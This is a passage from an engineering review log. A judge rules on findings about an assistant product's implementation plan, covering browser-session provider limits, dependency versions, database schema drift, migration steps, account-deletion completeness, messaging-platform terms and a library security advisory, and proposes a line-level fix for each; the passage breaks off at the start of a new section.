- What I checked: https://www.browserbase.com/pricing (fetched): Free "1 browser hour", "3 concurrent browsers", "15 minutes /session"; plans are Free, Developer, Startup, Scale (no "Hobby"). https://docs.browserbase.com/reference/api/create-a-session (fetched): `keepAlive` "Available on the Hobby Plan and above"; timeout 60-21,600 s. The runner opens every task session with `timeoutSec: 15 min + 5 min, keepAlive:true` (11238). The interface already has `caps.keepAlive` and `caps.maxSessionSec` (11486) and spike (d) checks keep-alive on Free (11476).
- Reasoning: The mechanism (provider caps) exists but the text never uses it, and 20 min exceeds Free's 15-minute session. F-FEAS-4 overstates: a login session holds its CDP connection (11300), so a Free-plan login works within 15 minutes; what Free loses is keep-alive across disconnects (submit holds) and long takeovers.
- Fix to apply: In BA15 (11211) append: "`timeoutSec = min(step budget + 5 min, caps.maxSessionSec)`; when `caps.keepAlive` is false (Browserbase Free), submit holds are skipped (the executor always replays, 12.3.5 step 2), takeovers must finish inside the session, and Settings says so." In 12.3.2 line 11227 replace "which the runner respects (BA15)" with that sentence's reference. Spike (d) also records which public plan the API reference's "Hobby Plan" is.


#### JD-9: Stagehand's `v3-latest` line takes zod 3 as a peer; the plan frames v4 as the only choice

Covers: from F-P3A-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: feasibility
- Plan location: BA2 line 11198; BA17 line 11213; 12.3.14 line 11663; Q40 line 13284.
- What I checked: `npm view @browserbasehq/stagehand dist-tags` -> `v3-latest: 3.7.3`, `latest: 4.3.0`; 3.7.3 (published 2026-08-28) has `peerDependencies.zod: ^3.25.76 || ^4.2.0` (a peer, not a dependency as the reviewer wrote) and `dependencies.ai: ^5.0.185`; 4.3.0 (2026-10-20) has `dependencies.zod: 4.4.3`, `engines.node: >=22.18.0`. App: `zod ^3.24.2` resolved 3.25.76 (`pnpm-lock.yaml:170-172`), `ai ^6.0.78` (`package.json:68`). Docs: v3 reference documents `selfHeal` and `serverCache` (default true); the v4 configuration page mentions none of `disableAPI`, `selfHeal`, `serverCache`.
- Reasoning: 3.7.x avoids the second zod major but brings a nested `ai@5`; neither line is free, so the spike should compare both rather than assume 4.x.
- Fix to apply: BA17 (11213) append: "The maintained `v3-latest` line (3.7.3) takes zod as a peer (`^3.25.76 || ^4.2.0`) and depends on `ai@^5`; WP60's spike (f) runs on 3.7.x and 4.x and pins the one that passes with fewer duplicate majors." Same clause in 11663 and Q40.


#### JD-10: Browserbase `allowedDomains` is experimental and silent on redirects and downloads

Covers: from F-P3A-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: BA4 line 11200; 12.3.4 line 11266; WP60 spike (c) line 11476.
- What I checked: https://docs.browserbase.com/platform/browser/security/allowed-domains (fetched): "This feature is experimental and its behavior may change"; top-frame only; no mention of redirects or downloads. The plan already applies a CDP `Fetch.requestPaused` main-frame filter for local Chrome (11322).
- Reasoning: The KPI "navigations outside allowed domains = 0" should rest on our own layer.
- Fix to apply: Spike (c): "and redirect chains and download URLs". BA4: "the CDP main-frame filter of 12.3.7 also runs on Browserbase sessions, so our layer, not the provider's, is the one that must hold".


#### JD-11: "The Mac mini's own Chrome" / "This computer's Chrome" names a browser the user never uses

Covers: from F-P3A-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: lines 10977, 11188, AC60.3 line 11429.
- What I checked: 12.3.7 (11319): Chrome for Testing in the worker container, "the user's everyday Chrome profile is never used".
- Reasoning: The label promises the user's signed-in Chrome.
- Fix to apply: Replace both phrases with "a private browser on this server" and add to the Settings copy (AC60.3): "a separate Chrome you sign into in the live view".


#### JD-12: `BrowserTask` is mapped two ways

Covers: from F-P3A-11; merged: F-DATA-7 (BrowserTask part)

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 12.3.10 lines 11385, 11413.
- What I checked: `composio_claw_browser_task` occurs only at 11385 and 11413; `assistant_browser_task` at 9546-9547, 10451, 10569, 12626, 12987.
- Reasoning: The RLS comment would name a table that does not exist.
- Fix to apply: Replace both occurrences with `assistant_browser_task`.


#### JD-13: Login sessions occupy one of two `browser` slots per machine for as long as the user takes

Covers: from F-P3A-12

- Verdict: ACCEPT
- Severity (judged): low
- Category: feasibility
- Plan location: 12.3.6 line 11300; 12.2 jobs table line 11167; WP50 lines 9179, 9533.
- What I checked: `browser` queue "concurrency 2 per machine" (9179, 9533) carries `browser_login_session` (11167), which "holds the CDP connection with no model attached" (11300); cloud worker is one `shared-cpu-1x` 1 GB (`fly.worker.toml:27-29`).
- Reasoning: Two users signing in block every browser step and every browser submit on the cloud worker.
- Fix to apply: 11167: move `browser_login_session` to its own `browser_login` queue ("Browserbase: concurrency 8 per machine, it holds only a socket; local Chrome: counts against the `browser` cap"); register it in WP16's `process-job.ts` list (11519).


#### JD-14: Trigger coalescing does not give "one triage per 10 minutes"

Covers: from F-P3B-1

- Verdict: ACCEPT
- Severity (judged): medium
- Category: correctness
- Plan location: AE7 line 11702; 12.4.3 line 11757; AC67.1 line 11935; env 12008.
- What I checked: the formula `runAt = max(now + WINDOW, lastOccurrenceStart + MIN_GAP)` rounded up to 2 minutes, dedupe only on identical `runAt` (P2002). With no started occurrence in the burst, events at 0:00:30 and 0:02:30 compute 0:04 and 0:06, two occurrences 2 minutes apart; the only other gate (no concurrent run) serialises without coalescing.
- Reasoning: The cost bound AE7 promises is not produced by the mechanism; AC67.1 passes only for events in one 2-minute bucket.
- Fix to apply: Replace the first sentence of 11757 with: "`coalesceRoutineOccurrence(routineKey)` does nothing when an occurrence of the routine is `pending` with `runAt > now()` (it absorbs the event); otherwise `runAt = max(ceil2min(now + TRIGGER_COALESCE_WINDOW_MS), lastStartedAt + TRIGGER_MIN_GAP_MS)`, moved into working hours, and `createTaskOccurrence` with `occurrenceKey = trg:<cronJobId>:<runAtISO>` (P2002 -> ignore)." AC67.1: events at 0:00, 1:30 and 3:00 make one occurrence.


#### JD-15: Real-time updates have no stale-worker branch

Covers: from F-P3B-2

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: reliability
- Plan location: 12.4.2 lines 11722-11737; 7.8 line 3724; 12.9 line 13168; AC66.6 line 11931.
- What I checked: 3724: "The app enqueues a new kind only when a fresh heartbeat lists it"; 13168 requires a green heartbeat before Phase 3; the route's step 7 enqueues unconditionally and returns 200. AE6/11757: a lost event only delays triage until the polling backstop.
- Reasoning: Not production's current shape (Phase 3 requires a worker), and loss is a delay, not data loss; but the route contradicts 7.8's rule when the worker goes stale and Settings stays green. Medium -> low.
- Fix to apply: Step 7 (11735): "if no fresh heartbeat lists `composio_event`: record the row, return 200, do not enqueue, set `IntegrationWebhook.status = paused_worker` (Settings: 'Real-time updates paused: background worker offline'); the Phase 2 re-drive replays those rows when the heartbeat returns". `enableRealtime` requires readiness `realtime` (fresh heartbeat). Add the stale case to AC66.6.


#### JD-16: `TASK_LLM_VERIFIER` default stated as `off` and `steps`

Covers: from F-P3B-4

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 11813, 12032 (`off`) vs 13195 (`steps`).
- What I checked: all three lines as quoted; 13172 turns it on only after golden bars.
- Reasoning: Two defaults for one flag.
- Fix to apply: Line 13195: "`steps`, 40, 2" -> "`off`, 40, 2".


#### JD-17: 5.5.2's webhook sketch contradicts 12.4.2 and names fields the SDK lacks

Covers: from F-P3B-5

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 5.5.2 lines 2790-2800.
- What I checked: 2794-2799 use `[webhookId]`, SDK `verifyWebhook`, `metadata.id (ti_*)`, `payload.userId`. SDK `composio-Ds1Z80p8.d.mts:3445-3470`: V3 schema has `metadata.{log_id, trigger_slug, trigger_id, connected_account_id, auth_config_id, user_id}`, no `metadata.id`; 12.4.2 uses `[routeKey]` and its own HMAC (AE3).
- Reasoning: An implementer reading 5.5.2 would map on non-existent fields.
- Fix to apply: Replace lines 2793-2800 with "See 12.4.2 (route key, own HMAC per AE3, V3 `metadata.trigger_id`, `user_id`, `connected_account_id`)".


#### JD-18: The Composio signing secret's encoding is answerable from the SDK

Covers: from F-P3B-6

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: AE3 line 11698; WP68 spike line 12000.
- What I checked: `node_modules/@composio/core/dist/index.mjs:3997-4006` (`hmacSha256Base64`: `new TextEncoder().encode(secret)` -> `importKey("raw", ...)`), `:4583` signs `${webhookId}.${webhookTimestamp}.${payload}`; no `whsec_` strip, no base64 decode.
- Reasoning: A helper parameterised only on header names cannot serve both Svix-style (base64 key) and Composio (raw key).
- Fix to apply: AE3: replace "whether Composio's secret is used raw or base64-decoded is pinned by the WP68 spike" with "the SDK keys the HMAC with the secret's raw UTF-8 bytes (`index.mjs:3997-4006`); `verifyStandardWebhook` takes `{ headerNames, secretEncoding: 'raw' | 'svix' }` (Composio raw, Resend svix); the spike confirms against one live delivery".


#### JD-19: 12.4.2's inbound insert omits `senderId` and the re-drive's coverage of `composio` rows

Covers: from F-P3B-7

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: reliability
- Plan location: 12.4.2 lines 11733-11737; 11.7.3 lines 9964-9979; line 1248.
- What I checked: main `prisma/schema.prisma:520-536`: `senderId String` NOT NULL, no default; 11.7.3 does not change it; step 4 inserts `(source, externalId, instanceId)` only. `providerRefs Json?` DOES exist in 11.7.3 (9971), and Phase 2's re-drive still starts from `received` (1248), so the reviewer's status-name and "no column named" points are wrong.
- Reasoning: The insert as written fails on NOT NULL; whether the re-drive replays `composio` rows (which have no `payloadEnc`) is unstated.
- Fix to apply: Step 4 (11734): add `senderId = <connected_account_id or "composio">` and "`providerRefs` holds the mapped ids"; after step 7: "the Phase 2 re-drive tick replays `source = 'composio'` rows left `received` for 2 minutes from `providerRefs`".


#### JD-20: Verifier `missing` strings re-enter the rerun as a trusted note

Covers: from F-P3B-8

- Verdict: ACCEPT
- Severity (judged): low
- Category: security
- Plan location: 12.4.6 lines 11804-11812; E3 lines 13076-13082.
- What I checked: `missing: z.array(z.string().max(80)).max(3)`; "`retry` reruns the step once with a `<step-failed>` note listing `missing`" (11811); E3 requires untrusted inputs to be replayed only in `<untrusted>` blocks.
- Reasoning: Model output over untrusted input is itself tainted under D6.
- Fix to apply: 11811 append: "the note is rendered inside `<untrusted source="verifier">` when any verifier input was untrusted, and the rerun inherits the step's taint".


#### JD-21: Routine lint prefills a rule sheet with addresses a model may have written

Covers: from F-P3B-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: security
- Plan location: 12.4.9 line 11839; AC71.6.
- What I checked: 11839 "prefilled with the addresses the prompt names (each must still be typed or in Sent)"; main's chat `schedule` tool creates `CronJob` rows (`agent/tools/schedule.ts:38`).
- Reasoning: "typed" is ambiguous for a prefilled value; AE8's boundary is the defence.
- Fix to apply: 11839: replace the parenthesis with "(the sheet shows them as suggestions; an address counts only when the user types it or it is in the sending account's Sent mail; prompts created by the `schedule` tool never supply suggestions)".


#### JD-22: Rollout sentence orders triggers before multi-account, against 12.6.1

Covers: from F-P3B-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 12.9 step 2 line 13172; 12.6.1 line 12589 ("3 precedes 4"); WP69 deps 11985.
- What I checked: lines as quoted.
- Reasoning: Migration 3 (connections) must deploy before migration 4 (triggers).
- Fix to apply: 13172: "`ASSISTANT_TRIGGERS_ENABLED` after WP68's contract spike (migrations 2, 3 and 4; migration 3 ships with the flag off) ...; `ASSISTANT_MULTI_ACCOUNT_ENABLED` and its backfill job may turn on later".


#### JD-23: "Relations to the five new tables" vs four instance relations

Covers: from F-P3B-12

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 12.4.10 line 11897; 12.6.3 lines 12660-12669; 12.6.4 lines 12897-12912.
- What I checked: `ComposioClawInstance` gains four 12.4 relations; `TaskDependency` relates only to `Task` and has a bare `instanceId`.
- Fix to apply: 11897: "the relations to the four new tables keyed on the instance; `TaskDependency` cascades through `Task`".


#### JD-24: `AssistantSettings.proactivity` is in no schema diff

Covers: from F-DATA-3

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: consistency
- Plan location: 11.7.3 lines 9905-9914; 10.8 lines 6170-6195; 8.3 line 4265; dependents 1055, 1941, 11711, 11817, 13293.
- What I checked: `proactivity` appears in prose at 230, 1020, 1055, 1166, 1941, 4265, 11711, 11817, 11965, 13293 and in 8.7's enum row (4351), never in 10.8, 11.7.3 or 12.6.3; `houseDailyBudgetUsd`, `browserAllowedDomains`, `primaryIdentityId`, `policy Json` appear only at 4265 (and 1055).
- Reasoning: The worth-notifying judge gates on a column nobody creates; a missing mechanism for a promised property (medium, not high: one column fixes it).
- Fix to apply: 11.7.3 `AssistantSettings` (9905-9914) add `+ proactivity String @default("digest") // off | digest | normal (5.2)`; 8.3 line 4265: delete `primaryIdentityId` (use `primaryRoute`), `policy Json?`, `houseDailyBudgetUsd`, `browserAllowedDomains String[]` or add them to 11.7.3 with a WP each.


#### JD-25: 8.7's enum table disagrees with the diffs

Covers: from F-DATA-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 8.7 lines 4334-4362 vs 11.7.2 lines 9744-9784, 12.6.1 line 12579.
- What I checked: `TaskStatus` "planned" (4346) vs `planning` (9745); `WaitpointKind` in 11.7.2 has `plan_acceptance` and `task_dependency` (9758-9765) while 8.7 puts `task_dependency` in Phase 3; `RunSurface` in 11.7.2 has `email`, no `voice` (9774-9783); `MessageSource` row lists `voice system` and `trigger` that no diff adds.
- Reasoning: Section 8 states the diffs are authoritative (4055), so this is a summary error (low), but it is the table zod tuples get checked against.
- Fix to apply: Regenerate 8.7 (4334-4362) from 10.8, 11.7.2 and 12.6.1/12.6.2; rename "planned" to `planning` at 1705-1707 and 4346; move `AssistantProactivity`, `NotificationDetail`, `NotificationUrgency`, `DeliveryStatus` to the string-set table.


#### JD-26: 8.3 names Phase 2 columns 11.7 never defines

Covers: from F-DATA-5

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 8.3 lines 4259-4273; 10.8 line 6711.
- What I checked (grep over the plan): `digestKey` only 4264; `deliveryTarget` only 1957, 4270; `indexingStatus`, `consolidationLocalTime` only 4271; `AssistantAction.inboundEventId` only 4264 (the column is on `Message`, 9889); `stepDedupeKey` and `groupKey` exist in 11.7.3 (9921, 9936) and are absent from 8.3.
- Reasoning: Summary drift; diffs are authoritative (4055), hence low.
- Fix to apply: Rewrite 8.3's "Columns added to existing models" bullets from 11.7.3 (drop `inboundEventId`, `digestKey`, `cronJobId`, `deliveryTarget`, `lastErrorClass` on `CronJob`, `indexingStatus`, `consolidationLocalTime`; add `stepDedupeKey`, `groupKey`); align the `UsageCounter` metric names at 4272 with 10525.


#### JD-27: 8.4 promises hash chaining 12.11 defers; `ConnectionHealth` re-key not diffed; push keys already nullable

Covers: from F-DATA-6

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 8.4 lines 4291, 4296; 12.6.1 line 12582; 12.6.3 prose 12714; 12.11 line 13274; 11.7.4 `ConnectionHealth` 10197-10212.
- What I checked: `prevHash`/`rowHash` only at 2983, 4291, 13274 (13274 lists it as "built by no work package"); `ConnectionHealth.subject` is a string (`toolkit:<slug> | ...`) with `@@unique([instanceId, subject])`; Web Push columns are `String?` at 9993-9996.
- Reasoning: The re-key needs no column (a subject value `toolkit:<slug>:<connectedAccountId>` suffices), so the reviewer's "add a column" fix is more than needed.
- Fix to apply: Delete "; per-row hash chaining (`prevHash`, `rowHash`)" from 4291; delete "; Web Push keys become nullable" from 4296; in 12.6.3 add "`ConnectionHealth.subject` takes `toolkit:<slug>:<connectedAccountId>` for Composio connections (migration 3 rewrites existing rows)".


#### JD-28: 11.4.9 slices lag 11.7.4's value sets

Covers: from F-DATA-7

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 11.4.9 lines 8306, 8320, 8324 vs 11.7.4 lines 10097-10098, 10134, 10153.
- What I checked: `TaskEvent.type` lacks `parked | resumed`; `resolvedVia` lacks `browser`; `AgentRun.purpose` is `burst | plan | turn` vs `turn | continuation | plan | burst | browser | hydra_migrate`.
- Fix to apply: Copy 11.7.4's value lists into 8306, 8320 and 8324 (the `BrowserTask` map name is fixed by JD-12).


#### JD-29: `InboundEvent.instanceId` FK and `AccountDeletion` retention stated two ways

Covers: from F-DATA-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 8.1 line 4068; 8.3 line 4259; 11.7.3 line 9975; 8.8 lines 4403, 4410; 11.7 line 9721.
- What I checked: 4068 and 9975 give Phase 2's `instanceId` a cascading relation; 4259 says "(no foreign key, set once routed)". 4410 describes Phase 1 deletion, when the rows have no `instanceId`, so it is correct as written. 4403 "Kept as the record of the deletion" vs 9721 "finished `AccountDeletion` rows 30 days after `done`"; the model (10477-10487) holds ids and step states only.
- Reasoning: The FK contradiction is one line; for retention, 8.1 (4068: "must outlive what they delete") and 6.7's completeness record favour keeping a content-free row.
- Fix to apply: 4259: "`instanceId` (nullable, cascading relation, 11.7.3)"; leave 4410; 9721: delete "and finished `AccountDeletion` rows 30 days after `done`".


#### JD-30: The phase that drops `McpServer` and `telegramChatId` is stated three ways

Covers: from F-DATA-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 8.6 line 4325; 11.5.9 line 8784; 11.7.3 lines 9877, 10000; 12.11 line 13276.
- What I checked: 4325 "P3: `McpServer` dropped"; 8784 "until Phase 3 drops it (11.12)"; 9877/10000 and 13276 "no work package yet (12.11)".
- Fix to apply: 4325 P3 cell -> "drop: no work package yet (12.11)"; 8784 "until Phase 3 drops it (11.12)" -> "until a later cleanup drops it (12.11)".


#### JD-31: Migration baseline is stale by nine migrations

Covers: from F-DATA-10 (baseline part); merged: F-P3B-11 (12575 migration-base part)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 8.2 lines 4099-4111; 8.1 line 4066; 11.7.1 line 9725; 12.6.1 line 12575.
- What I checked: `ls prisma/migrations` at bb9c90c ends with `20261022030000_mcp_server_headers`, `20261026120000_radar_competitors_growable`, `20261026130000_radar_categories`, `20261026140000_radar_roster_budget`, `20261027150000_assistant_sorting_consent`, `20261027160000_office_feed`, `20261028100000_office_smoke_break`, `20261028120000_radar_account_marks`, `20261028130000_office_smoke_break_notes`.
- Reasoning: Ordering still works (new migrations get later timestamps), so only the inventory is stale; the Office rows' consequences are Judge B's.
- Fix to apply: Extend the 8.2 table through `20261028130000_office_smoke_break_notes`; at 4066, 9725 and 12575 say "after main's newest migration (`20261028130000_office_smoke_break_notes` at `bb9c90c`)".


#### JD-32: Account deletion anonymises two Radar actor fields; main has eleven

Covers: from F-DATA-10 (distinct sub-point, widened)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: privacy
- Plan location: 6.7 / WP53 step 8, line 9261; 8.6 radar row; AC55.5 line 9345.
- What I checked: step 8 replaces only `RadarSettings.slackSenderUserId`/`slackSenderEmail` and `radar_action.actorUserId`/`actorEmail`. Main's `radar_*` email columns at bb9c90c: `RadarSettings.updatedByEmail`, `RadarCompetitor.addedByEmail`, `pausedByEmail`, `RadarCategory.createdByEmail`, `RadarRep.addedByEmail`, `RadarRepEvent.actorEmail`, `RadarCompany.triageByEmail`, `ownerEmail`, `markedByEmail` (schema grep). Five of these already existed at `646d5e3` (`git show 646d5e3:prisma/schema.prisma`: `updatedByEmail`, `RadarRep.addedByEmail`, `RadarRepEvent.actorEmail`, `triageByEmail`, `ownerEmail`). These rows are mirrored into the shared Radar HydraDB collection (CLAUDE.md, `server/radar/hydra-sync.ts`).
- Reasoning: Deletion completeness is a promised property; the deleted user's email survives in Neon and in the shared collection. The reviewer named only `markedByEmail`.
- Fix to apply: Line 9261: replace the Radar clause with "replace every Radar actor field that names this user with 'deleted user': `RadarSettings.slackSenderUserId`, `slackSenderEmail`, `updatedByEmail`; `radar_competitor.addedByEmail`, `pausedByEmail`; `radar_category.createdByEmail`; `radar_rep.addedByEmail`; `radar_rep_event.actorEmail`; `radar_company.triageByEmail`, `ownerEmail`, `markedByEmail`; `radar_action.actorUserId`, `actorEmail`, then let the next Radar HydraDB sync upsert them"; AC55.5: "and no `radar_*` column names my email".


#### JD-33: A raw-SQL-only migration needs `--create-only`

Covers: from F-DATA-11

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness
- Plan location: 10.8 line 6050; 8.2 migration 2 row line 4119.
- What I checked: migration 2 `_tenant_rls` is "Raw SQL only" (4119); 6050 says each is generated with `npx prisma migrate dev --name <name>`. The second half of the finding is already handled: WP14's file list modifies `scripts/migrate-deploy.mjs` "(the URL chain, then `scripts/db-roles.ts`)" (5702); main's script spawns only `prisma migrate deploy` (`scripts/migrate-deploy.mjs:30-34`).
- Reasoning: `migrate dev` with no schema diff creates no migration; `--create-only` makes the empty file to edit (Prisma's documented customising path; not run here).
- Fix to apply: 6050 append: "the raw-SQL migration 2 is created with `npx prisma migrate dev --create-only --name tenant_rls` and its SQL written by hand".


#### JD-34: 1:1 rule broken by two Phase 3 models; the old v1 script would double-wrap v2 ciphertext

Covers: from F-DATA-13

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency / reliability
- Plan location: 8.1 line 4068; 12.6.4 lines 12719-12722, 12806-12809; WP15 lines 5708-5721.
- What I checked: `BrowserSettings` and `IntegrationWebhook` use `id @default(cuid())` + `instanceId @unique`. `scripts/encrypt-composio-keys.mjs` (main) selects rows `WHERE "<column>" NOT LIKE 'enc:v1:%'` and writes `enc:v1:` (lines 50-59, 76-90): after WP15 it would select every `enc:v2:` value and wrap it again in v1, breaking the key. The plan never names the script.
- Reasoning: The script defect is sharper than the reviewer stated (corruption, not just reintroducing v1).
- Fix to apply: 12719-12722 and 12806-12809: `instanceId String @id` (drop `id`); WP15 files to modify: "delete `scripts/encrypt-composio-keys.mjs` (replaced by `reencrypt-secrets.ts`; it re-wraps any non-`enc:v1:` value, `enc:v2:` included)".


#### JD-35: Owner's-asks table states "Signal has no bot API" as fact

Covers: from F-FEAS-1

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: line 76; also 893; vs 1496.
- What I checked: 76 and 893 state it flatly; 1496 marks it UNVERIFIED.
- Fix to apply: 76: "Signal publishes no bot API (no first-party statement found, 5.2.13); the only maintained route is the unofficial `signal-cli` bridge, ..."; 893: "No Signal; no published bot API (5.2.13)".


#### JD-36: Signal's terms also bar automated account creation

Covers: from F-FEAS-2

- Verdict: ACCEPT
- Severity (judged): low
- Category: feasibility
- Plan location: 1497, 13349, 13412-13414.
- What I checked: https://signal.org/legal/ (fetched): must not "create accounts for our Services through unauthorized or automated means"; also "bulk messaging, auto-messaging, and auto-dialing".
- Fix to apply: 13.6.1 registration (13412) and the disclosure text (13414) add: "Signal's terms also bar creating accounts through unauthorized or automated means; registering the bot number with signal-cli may itself breach them."


#### JD-37: Stale WhatsApp UNVERIFIED markers in 5.2.12

Covers: from F-FEAS-3

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 1489-1490 vs 8692-8693.
- What I checked: Meta media page (fetched): "Media URLs expire after 5 minutes"; "Media IDs in webhooks expire after 7 days". 11.5.7 states both and the error-code mapping with the Meta URL (I did not re-fetch the error-code page; the fix only defers to 11.5.7).
- Fix to apply: 1489: "media URLs expire after 5 minutes and webhook media ids after 7 days (11.5.7)"; 1490: replace "Meta's error-code mapping is UNVERIFIED and is recorded by the Phase 2 contract spike" with "the error-code mapping is in 11.5.7".


#### JD-38: Graph Outlook subscription lifetime is on Microsoft's page

Covers: from F-FEAS-5

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 13447.
- What I checked: https://learn.microsoft.com/en-us/graph/change-notifications-overview (fetched): Outlook message, event, contact "10,080 minutes (under seven days)"; with resource data "1440 minutes (under one day)".
- Fix to apply: Replace the UNVERIFIED clause and the nylas URL with "10,080 minutes, or 1,440 with resource data (https://learn.microsoft.com/en-us/graph/change-notifications-overview); WP93 uses basic notifications".


#### JD-39: "Resend keeps mail if the webhook is down" is not on the cited page

Covers: from F-FEAS-6

- Verdict: ACCEPT
- Severity (judged): low
- Category: feasibility
- Plan location: 1469.
- What I checked: https://resend.com/docs/dashboard/receiving/introduction (fetched): nothing about downtime, retries or retention independent of the webhook.
- Fix to apply: Replace the parenthesis with "(Resend's retry policy for a failing receiving webhook is UNVERIFIED; WP38's tick reconciles recent received emails with inbound rows if Resend's API lists them, settled in its spike)".


#### JD-40: Apple 4.8 likely applies to the store build

Covers: from F-FEAS-7

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: feasibility
- Plan location: 5.2.10 line 1454; N4 line 12100; 1526.
- What I checked: https://developer.apple.com/app-store/review/guidelines/ §4.8 (fetched): apps that use a third-party login "to set up or authenticate the user's primary account with the app must also offer ... another login service"; exceptions include "Your app exclusively uses your company's own account setup and sign-in systems". The hosted web sign-in offers Google (`auth.ts` `socialProviders.google`).
- Reasoning: Whether a device-grant app "uses" the web page's Google button is a reviewer's call; the plan marks it UNVERIFIED, which is honest. Choosing to pre-empt it is an owner call.
- Fix to apply: owner decision: Ship Sign in with Apple on the hosted cloud's web sign-in before the first App Store submission, or wait for App Review to ask?


#### JD-41: §4.7's "directly or indirectly" leaves the hosted operator a residual risk

Covers: from F-FEAS-8

- Verdict: ACCEPT
- Severity (judged): low
- Category: feasibility
- Plan location: 281, 339 (also 1201, 1483).
- What I checked: Meta terms (fetched, last modified 2026-09-23): AI Providers barred "whether directly or indirectly" where AI is the "primary (rather than incidental or ancillary) functionality". The plan concedes the indirect case for Tech Provider at 1482.
- Fix to apply: 281 "hits one user rather than the service" and 339 "a ban hits one user's number, not the service" -> "hits one user's number, not the other users; §4.7 also covers indirect access, so the hosted operator keeps a residual policy risk".


#### JD-42: Twilio's default opt-out keywords include REVOKE and OPTOUT; HELP/INFO are not defaults

Covers: from F-FEAS-9

- Verdict: ACCEPT-MODIFIED
- Severity (judged): info
- Category: correctness
- Plan location: 13426.
- What I checked: https://www.twilio.com/docs/api/errors/30630 (fetched): opt-out STOP, UNSUBSCRIBE, END, QUIT, STOPALL, CANCEL, REVOKE, OPTOUT; opt-in START, YES, UNSTOP; help keywords only under Advanced Opt-Out.
- Fix to apply: 13426: add REVOKE and OPTOUT to the opt-out list; "and HELP and INFO" -> "and HELP and INFO when Advanced Opt-Out is on".


#### JD-43: O1 cites the policy without the AI clause

Covers: from F-FEAS-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 3243, 9097, 13354, 13908.
- What I checked: https://developers.google.com/terms/api-services-user-data-policy (fetched): no AI or model-training statement. https://developers.google.com/workspace/workspace-api-user-data-developer-policy (fetched): may not use data "to create, train, or improve a machine learning or artificial intelligence model", except "beyond that specific user's personalized model".
- Fix to apply: 13908 and 3243: name and link the Workspace API User Data and Developer Policy with that clause beside the User Data Policy and Limited Use.


#### JD-44: Main already sends HydraDB's documented nested filter

Covers: from F-FEAS-11

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: 5.4.15 line 2575.
- What I checked: `src/server/clients/hydradb.ts:305-311` sends `metadata_filters: { additional_metadata: ... }`; the 400 fallback is at `agent/tools/hydra-memory.ts:141-147`; https://docs.hydradb.com/essentials/v2/query (fetched): "free-form per-document fields must be nested under `additional_metadata`", no deprecated form described.
- Fix to apply: 2575: delete "whether the deprecated bare `additional_metadata` filter form (used at `hydradb.ts:305-311`, ...) will be removed" and "move to the documented filter form"; keep "whether `metadata_filters.additional_metadata` accepts several keys at once" as the open item.


#### JD-45: better-auth advisory scheduled for Phase 3

Covers: from F-FEAS-12

- Verdict: REJECT
- Severity (judged): info
- Category: security
- Plan location: 1526; 4437; 4964; 12098; 12552; 13284; Appendix row 13979.
- What I checked: https://github.com/advisories/GHSA-g38m-r43w-p2q7 (fetched): `better-auth` "< 1.6.11", patched "1.6.11", CVSS 8.3, pre-account hijacking via OAuth auto-linking; mitigations `disableImplicitLinking: true`. Main: `better-auth ^1.4.18` (`package.json:69`); the guard runs only under the lock (`src/server/auth.ts:299-312`, `if (lock && ...)`). The plan's Phase 0 makes the guard unconditional "in every configuration, not only under `AUTH_DOMAIN_LOCK`" (4437) and states "this guard closes the path on the installed 1.4.18" (4964); 12552 and Q40 (13284) already let the owner pull the upgrade into Phase 0.
- Reasoning: The reviewer's premise ("the mitigation is configuration ... until Phase 3") misreads the plan: Phase 0 fixes it in code, and moving the library upgrade earlier is already an open owner option. The advisory facts are right.
- Fix to apply: none.


### Judge E: reliability, the native app and timers without the worker


#### JE-1: Canonical verdict: timer-dependent behaviour on a deployment without the worker

Covers: cluster owner; from F-P2C-2, F-ARCH1-5, F-P1B-7, F-P3B-2, F-P1B-11, F-P2B-8, F-P2B-14, F-P2E-14, F-REL-8; timer parts of F-P2C-6b, F-P2A-7, F-P2B-13, F-ARCH1-8, F-REL-2

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: reliability / consistency
- Plan location: D20 (line 111), 5.1.1 (1036), 5.1.3 mode blockers (1074-1082), 5.3.8 (1806-1891), 7.8 (3694-3769, esp. the "No worker" table 3762-3769), 11.10 (10825), 12 intro (10971), 12.9 (13168)
- What I checked:
  - `vercel.json:1-20`: four crons, `/api/cron/trustclaw` `0 14 * * *`, `/api/voice/keepalive` `0 0 * * *`, `/api/radar/scan` `0 14 * * *`, `/api/radar/roster` `0 13 * * 1`. Nothing sub-daily.
